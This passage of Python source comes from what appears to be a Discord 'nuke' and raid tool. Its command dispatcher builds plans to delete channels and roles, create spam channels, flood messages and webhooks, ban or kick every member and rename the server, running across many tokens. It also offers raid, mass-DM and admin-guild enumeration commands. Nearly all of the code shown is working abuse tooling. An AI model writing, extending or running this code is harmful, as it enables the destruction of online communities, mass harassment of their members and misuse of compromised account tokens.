                    if l.strip() and not l.startswith("#")]
        else:
            print(f"[nuke] token file not found: {tf}", flush=True)
    seen: set[str] = set()
    uniq = []
    for t in out:
        if t not in seen:
            seen.add(t)
            uniq.append(t)
    return uniq


def _dn():
    """The discord.py backend for the nuke, or None when it is not installed."""
    try:
        from . import dn
        return dn
    except ImportError:
        return None


def run(cmd: str, args) -> None:
    if cmd == "nuke":
        plan = NukePlan(
            rename=getattr(args, "rename", None) or None,
            delete_channels=args.all or args.channels,
            delete_roles=args.all or args.roles,
            create_channels=args.create or (40 if args.all else 0),
            channel_name=args.channel_name,
            spam_per_channel=args.spam or (30 if args.all else 0),
            spam_message=getattr(args, "message", None) or None,
            role_rename=(args.all or getattr(args, "rename_roles", False)) and not (
                args.all or args.roles
            ),
            role_name=getattr(args, "role_name", "nuked"),
            webhook_spam=args.all or args.webhooks,
            ban_all=args.all or args.ban,
            kick_all=args.kick,
            concurrency=args.concurrency,
        )
        tokens = _tokens_from(args)
        if not tokens:
            print("[nuke] no token given", flush=True)
            return
        mode = getattr(args, "mode", "auto") or "auto"
        if mode == "user":
            print("[nuke] the nuke runs on a bot token — token type set to bot",
                  flush=True)
        backend = _dn()
        if backend is not None:
            backend.nuke_many(tokens, args.guild, plan)
        else:
            print("[nuke] discord.py is not installed — falling back to the "
                  "raw REST path.  pip install discord.py", flush=True)
            asyncio.run(nuke_many(tokens, args.guild, plan, mode))
    elif cmd == "guilds":
        tokens = _tokens_from(args)
        if not tokens:
            print("[guilds] no token given", flush=True)
            return
        for token in tokens:
            gs, who, err = fetch_guilds(token, mode=getattr(args, "mode", "auto") or "auto")
            if err:
                print(f"\n[guilds] {err}", flush=True)
                print("[guilds] run: python -m mtool discord doctor --token <token>",
                      flush=True)
                continue
            print(f"\n[{who}]  {len(gs)} guilds with admin/manage", flush=True)
            for g in gs:
                print(f"  {g.id}  {g.name[:44]:44s}  {g.badge()}", flush=True)
    elif cmd == "doctor":
        tokens = _tokens_from(args)
        if not tokens:
            print("[doctor] no token given", flush=True)
            return
        for token in tokens:
            run_doctor(token)
    elif cmd == "check":
        tokens = _tokens_from(args)
        if not tokens:
            print("[check] no token given", flush=True)
            return
        for token in tokens:
            pf = asyncio.run(preflight(token, args.guild,
                                       getattr(args, "mode", "auto") or "auto"))
            pf.report("check")
            print("", flush=True)
    elif cmd == "raid":
        asyncio.run(raid(args.tokens, args.invite, args.messages, args.channels, args.concurrency))
    elif cmd == "dm":
        asyncio.run(mass_dm(args.token, args.targets, args.message, args.concurrency))
    elif cmd == "leave":
        asyncio.run(leave_all(args.token))
    elif cmd == "rename":
        asyncio.run(rename_all(args.token, args.pattern))
    elif cmd == "info":
        async def _info():
            async with Discord(args.token) as d:
                me = await d.me()
                if me is None:
                    print("[info] token rejected")
                    return
                print(f"user: {me['username']} ({me['id']})")
                gs = await d.guilds()
                print(f"guilds: {len(gs)}")
                for g in gs[:25]:
                    perms = int(g.get("permissions", 0))
                    admin = "ADMIN" if perms & 0x8 else ""
                    owner = "OWNER" if g.get("owner") else ""
                    print(f"  {g['id']}  {g.get('name','?'):40s} {admin} {owner}")
        asyncio.run(_info())
